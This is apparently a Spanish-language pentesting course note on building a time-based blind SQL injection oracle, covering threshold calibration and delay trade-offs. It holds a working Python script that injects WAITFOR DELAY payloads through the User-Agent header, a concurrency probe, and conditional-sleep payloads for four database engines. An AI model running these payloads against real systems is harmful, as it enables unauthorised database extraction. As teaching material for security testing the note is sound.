---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "El mismo oráculo midiendo el tiempo de respuesta en lugar del contenido, y el compromiso que impone elegir el DELAY"
Fecha de actualización: 2026-12-28
Nota previa: "[[06 - Identificar SQLi basada en tiempo]]"
Nota siguiente: "[[08 - Extracción de datos time-based]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
El oráculo temporal es conceptualmente idéntico al [[03 - Diseño del oráculo booleano|booleano]] —una función que responde `True`/`False` a una condición SQL—, pero cambia el indicador: en lugar de "¿cambió el contenido?", la pregunta es "¿tardó más de lo normal?". Cuando la inyección en el `User-Agent` no devuelve resultados ni errores, este es el único canal.

# El oráculo: condicionar el retardo

Se hace que el servidor espere **solo si** la condición es verdadera, usando `IF`:

```sql
SELECT ... WHERE ... = 'Mozilla...'; IF (q) WAITFOR DELAY '0:0:5'--
```

- `q` verdadera → el servidor espera 5 s antes de responder.
- `q` falsa → responde de inmediato.

<mark style="background: #ADCCFFA6;">El mismo concepto sirve para cualquier consulta condicional</mark>; solo cambia la sintaxis de la espera por motor.

# El umbral correcto (y por qué `> DELAY` no lo es)

El tiempo total de una petición es `base + retardo_inyectado`, donde `base` es todo lo demás: red, TLS, PHP, la consulta legítima. Comparar con `> DELAY` solo funciona si `base` es despreciable frente a `DELAY`.

```text
q falsa      →  t ≈ base
q verdadera  →  t ≈ base + DELAY
```

<mark style="background: #FF5582A6;">Si `base` es de 6 s y `DELAY` de 5 s, el caso falso también supera el umbral y el oráculo devuelve siempre `True`</mark>. El umbral correcto se pone a mitad de camino entre los dos casos:

```text
umbral = base_mediana + DELAY / 2
```

Y el `DELAY` se elige a partir de la **dispersión** de la línea base, no a ojo: si el percentil 95 de `base` es 1,2 s y la mediana 0,3 s, el jitter es de ~0,9 s y un `DELAY` de 3 s ya separa limpiamente los dos casos. La regla práctica: `DELAY ≥ 3 × (p95 − mediana)`, con un mínimo de 2 s.

# El oráculo en Python

```python
#!/usr/bin/python3
import requests, statistics, time

URL   = "http://SERVER_IP:8080/"
DELAY = 5
S = requests.Session()

def timed(ua):
    t0 = time.time()
    S.get(URL, headers={"User-Agent": ua}, timeout=DELAY + 15)   # timeout > DELAY
    return time.time() - t0

def calibrate(n=10):
    """Mide la línea base y fija el umbral."""
    muestras = sorted(timed("Mozilla/5.0") for _ in range(n))
    base = statistics.median(muestras)
    p95  = muestras[int(n * 0.95) - 1]
    jitter = p95 - base
    global DELAY, UMBRAL
    DELAY  = max(2, round(3 * jitter))
    UMBRAL = base + DELAY / 2
    print(f"[*] base={base:.2f}s jitter={jitter:.2f}s -> DELAY={DELAY}s umbral={UMBRAL:.2f}s")

def oracle(q, votos=1):
    """True si la condición es verdadera. `votos=3` para entornos ruidosos."""
    res = []
    for _ in range(votos):
        ua = f"';IF({q}) WAITFOR DELAY '0:0:{DELAY}'--"
        res.append(timed(ua) > UMBRAL)
    return max(set(res), key=res.count)      # voto por mayoría

calibrate()
if not oracle("1=1"):     raise SystemExit("payload roto: el caso verdadero no retarda")
if     oracle("1=0"):     raise SystemExit("falso positivo: baja DELAY o revisa la base")
print("[+] Oráculo temporal calibrado")
```

> [!warning]+
> El error de implementación más repetido: dejar `timeout=5` en `requests` con un `DELAY=5`. <mark style="background: #FFB86CA6;">Toda condición verdadera lanza una excepción y el oráculo devuelve `False` sistemáticamente</mark>. El `timeout` del cliente tiene que ser cómodamente mayor que el `DELAY`.

# El trade-off del `DELAY`

<mark style="background: #8000E1A6;">La elección del `DELAY` es el ajuste crítico del time-based</mark>:

| `DELAY` | Fiabilidad | Coste de 32 caracteres (7 preguntas/car.) |
| - | - | - |
| 1 s | Mala: el jitter de red lo imita | ~4 min |
| 3 s | Buena en redes estables | ~11 min |
| 5 s | Muy buena | ~19 min |
| 10 s | Excelente, pero roza timeouts de proxy | ~37 min |

El "voto por mayoría" del código de arriba es la forma correcta de comprar fiabilidad sin subir el `DELAY`: triplica las peticiones de las preguntas dudosas, no de todas. Una optimización práctica es votar solo cuando el tiempo medido cae cerca del umbral (±25 %).

# Paralelizar: se puede, con una prueba previa

Se repite que el time-based no se paraleliza. <mark style="background: #FFB8EBA6;">Es más matizado: cada hilo cronometra **su propia** petición, así que dos retardos solapados no se estorban</mark>. El problema real es otro: si el servidor no puede atender N peticiones a la vez —porque el *pool* de conexiones a la base de datos es pequeño, o porque PHP-FPM tiene pocos workers—, tus peticiones se **encolan** y todas tardan, dando `True` a todo.

La prueba que lo resuelve en 30 segundos:

```python
from concurrent.futures import ThreadPoolExecutor
ua = f"';WAITFOR DELAY '0:0:5'--"
with ThreadPoolExecutor(max_workers=4) as ex:
    ts = list(ex.map(lambda _: timed(ua), range(4)))
print(ts)   # ~[5.1, 5.2, 5.1, 5.2] -> se pueden paralelizar 4
            # ~[5.1, 10.2, 15.3, 20.4] -> se encolan: concurrencia 1
```

<mark style="background: #FF5582A6;">Si los tiempos crecen en escalones del tamaño del `DELAY`, el *pool* está saturado: baja a un hilo</mark>. Y en cualquier caso, saturar el pool degrada la aplicación para los usuarios reales — razón suficiente para ser conservador en producción.

> [!info]+
> Sintaxis de espera condicional por motor:
> - **MSSQL**: `;IF(q) WAITFOR DELAY '0:0:5'--` (necesita *stacked queries*).
> - **MySQL**: `AND IF(q, SLEEP(5), 0)` o `AND q AND SLEEP(5)`.
> - **PostgreSQL**: `AND (SELECT CASE WHEN (q) THEN pg_sleep(5) ELSE pg_sleep(0) END) IS NOT NULL`.
> - **Oracle**: `AND (SELECT CASE WHEN (q) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END FROM dual)=1`.
>
> El `ELSE pg_sleep(0)` de PostgreSQL no es redundante: los dos brazos del `CASE` deben devolver el mismo tipo, y `pg_sleep` devuelve `void`.

Con el oráculo temporal validado, la extracción usa exactamente los [[05 - Optimización de la extracción|algoritmos optimizados]] —aquí no son un lujo sino una necesidad, porque cada petición cuesta segundos—: [[08 - Extracción de datos time-based]].

> [!example]+ Proyecto del catálogo
> Un oráculo temporal ruidoso es una decisión estadística, no una comparación: el [[18 - Discriminador de oráculos temporales]] lo resuelve con tests de hipótesis y anula el jitter de red con single-packet attack y TCP timestamps.

> [!info]+ Fuentes
> - [PortSwigger — Blind SQLi with time delays](https://portswigger.net/web-security/sql-injection/blind#exploiting-blind-sql-injection-by-triggering-time-delays) (patrón de retardo condicional por motor)
> - [requests — Timeouts](https://requests.readthedocs.io/en/latest/user/advanced/#timeouts) (semántica del parámetro `timeout`)
